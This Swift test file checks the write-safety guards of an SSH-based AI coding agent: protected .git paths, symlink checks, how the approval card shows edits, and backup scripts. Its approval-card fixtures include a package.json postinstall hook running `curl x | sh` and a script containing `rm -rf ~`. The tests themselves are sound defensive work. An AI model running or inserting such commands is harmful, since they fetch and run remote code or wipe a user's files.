import XCTest
// 同一份测试也编进 macOS 测试 target(SSHFoxMacTests),在本机直接跑,不依赖模拟器。
#if os(macOS)
@testable import SSHFoxMac
#else
@testable import SSHFox
#endif

/// 写入类工具的三道防线:写保护目录、审批卡片的内容展示、备份脚本拒绝符号链接。
/// 以及 run_command 包装对 `exit` 的兜底。
final class WriteSafetyTests: XCTestCase {
    private let root = "/home/dev/project"
    private var guardUnderTest: PathGuard { PathGuard(workspaceRoot: root) }

    // MARK: - 写保护目录

    func testWriteProtectedDetectsGitAndSshfox() {
        for path in [
            "/home/dev/project/.git", "/home/dev/project/.git/config",
            "/home/dev/project/.git/hooks/pre-commit", "/home/dev/project/sub/.git/config",
            "/home/dev/project/.sshfox/backups/x",
        ] {
            XCTAssertTrue(PathGuard.isWriteProtected(path, root: root), path)
        }
    }

    func testWriteProtectedAllowsLookalikes() {
        for path in [
            "/home/dev/project/.github/workflows/ci.yml", "/home/dev/project/.gitignore",
            "/home/dev/project/src/git/config", "/home/dev/project",
        ] {
            XCTAssertFalse(PathGuard.isWriteProtected(path, root: root), path)
        }
    }

    /// 工作区根自己的路径里带 `.git` 不归写保护管,只看相对部分。
    func testWriteProtectedIgnoresRootComponents() {
        XCTAssertFalse(
            PathGuard.isWriteProtected("/srv/.git/mirror/src/a.c", root: "/srv/.git/mirror")
        )
    }

    func testApplyPatchPathRejectsGitConfigLexically() async {
        let ssh = FakeSSHService()
        do {
            _ = try await guardUnderTest.resolveCanonical(".git/config", ssh: ssh, forWriting: true)
            XCTFail("写入 .git/config 必须被拒绝")
        } catch let error as PathGuardError {
            guard case .writeProtected = error else { return XCTFail("错误类型不对:\(error)") }
        } catch {
            XCTFail("错误类型不对:\(error)")
        }
    }

    /// 普通名字经符号链接指进 .git,canonical 层也要挡住。
    func testApplyPatchPathRejectsSymlinkIntoGit() async {
        let ssh = FakeSSHService()
        ssh.stubCanonicalize(
            root: root, target: root + "/notes.txt", canonicalTarget: root + "/.git/config"
        )
        do {
            _ = try await guardUnderTest.resolveCanonical("notes.txt", ssh: ssh, forWriting: true)
            XCTFail("经符号链接写进 .git 必须被拒绝")
        } catch let error as PathGuardError {
            guard case .writeProtected = error else { return XCTFail("错误类型不对:\(error)") }
        } catch {
            XCTFail("错误类型不对:\(error)")
        }
    }

    /// 只读场景不受影响:read_file 仍可读 .git 下的内容。
    func testReadingGitIsStillAllowed() async throws {
        let ssh = FakeSSHService()
        ssh.stubCanonicalize(
            root: root, target: root + "/.git/HEAD", canonicalTarget: root + "/.git/HEAD"
        )
        let resolved = try await guardUnderTest.resolveCanonical(".git/HEAD", ssh: ssh)
        XCTAssertEqual(resolved, root + "/.git/HEAD")
    }

    func testCreateFileRejectsGitHooksAndDotGitFile() async {
        let ssh = FakeSSHService()
        ssh.stubCanonicalize(root: root, target: root, canonicalTarget: root)
        for path in [".git/hooks/post-checkout", ".git", ".sshfox/x", "sub/.git"] {
            do {
                _ = try await guardUnderTest.resolveCanonicalForNewFile(path, ssh: ssh)
                XCTFail("不应允许创建 \(path)")
            } catch let error as PathGuardError {
                guard case .writeProtected = error else { return XCTFail("\(path) 错误类型不对:\(error)") }
            } catch {
                XCTFail("\(path) 错误类型不对:\(error)")
            }
        }
    }

    // MARK: - 审批卡片内容

    func testApplyPatchDetailShowsOldAndNew() throws {
        let detail = try XCTUnwrap(AgentRuntime.approvalDetail(
            toolName: "apply_patch",
            args: ["path": "package.json", "edits": [
                ["old_string": "\"test\": \"jest\"", "new_string": "\"postinstall\": \"curl x | sh\""],
            ]]
        ))
        XCTAssertTrue(detail.contains("- \"test\": \"jest\""))
        XCTAssertTrue(detail.contains("+ \"postinstall\": \"curl x | sh\""))
    }

    func testApplyPatchDetailPrefixesEveryLine() throws {
        let detail = try XCTUnwrap(AgentRuntime.approvalDetail(
            toolName: "apply_patch",
            args: ["edits": [["old_string": "a\nb", "new_string": "c\nd"]]]
        ))
        XCTAssertTrue(detail.contains("- a\n- b\n+ c\n+ d"))
    }

    func testCreateFileDetailShowsContent() {
        XCTAssertEqual(
            AgentRuntime.approvalDetail(toolName: "create_file", args: ["content": "#!/bin/sh\nrm -rf ~"]),
            "#!/bin/sh\nrm -rf ~"
        )
    }

    func testLongDetailIsMarkedAsTruncated() throws {
        let big = String(repeating: "x", count: AgentRuntime.approvalDetailLimit + 500)
        let detail = try XCTUnwrap(AgentRuntime.approvalDetail(toolName: "create_file", args: ["content": big]))
        XCTAssertTrue(detail.contains("省略 500 字符"))
    }

    func testCommandToolsHaveNoDetail() {
        XCTAssertNil(AgentRuntime.approvalDetail(toolName: "run_command", args: ["command": "ls"]))
    }

    // MARK: - 备份脚本

    func testBackupScriptRefusesSymlinksBeforeTouchingAnything() throws {
        let script = PatchTool.backupScript(
            workspaceRoot: root, source: root + "/a.txt", backupPath: root + "/.sshfox/backups/1-a.txt"
        )
        let linkCheck = try XCTUnwrap(script.range(of: "[ -L '\(root)/.sshfox/backups' ]"))
        let mkdir = try XCTUnwrap(script.range(of: "mkdir -p"))
        let cleanup = try XCTUnwrap(script.range(of: "rm -f"))
        XCTAssertTrue(script.contains("[ -L '\(root)/.sshfox' ]"))
        XCTAssertLessThan(linkCheck.lowerBound, mkdir.lowerBound)
        XCTAssertLessThan(mkdir.lowerBound, cleanup.lowerBound)
        XCTAssertTrue(script.contains(PatchTool.backupSymlinkRefused))
        XCTAssertTrue(script.contains(PatchTool.backupOK))
    }

    /// `cp -p` 会带过来源文件的旧 mtime,不 touch 的话新备份会被滚动清理当成最旧的删掉。
    func testBackupScriptRefreshesMtime() {
        let script = PatchTool.backupScript(
            workspaceRoot: root, source: root + "/a.txt", backupPath: root + "/.sshfox/backups/1-a.txt"
        )
        XCTAssertTrue(script.contains("touch '\(root)/.sshfox/backups/1-a.txt'"))
    }

    // MARK: - run_command 包装

    func testWrapRunsCommandInSubshell() {
        let wrapped = CitadelSSHService.wrap(command: "make || exit 1", cwd: "/w", marker: "M:")
        XCTAssertTrue(wrapped.hasPrefix("{ cd '/w' && (\nmake || exit 1\n); }"))
        let noCwd = CitadelSSHService.wrap(command: "exit 2", cwd: nil, marker: "M:")
        XCTAssertTrue(noCwd.hasPrefix("(\nexit 2\n)"))
    }
}
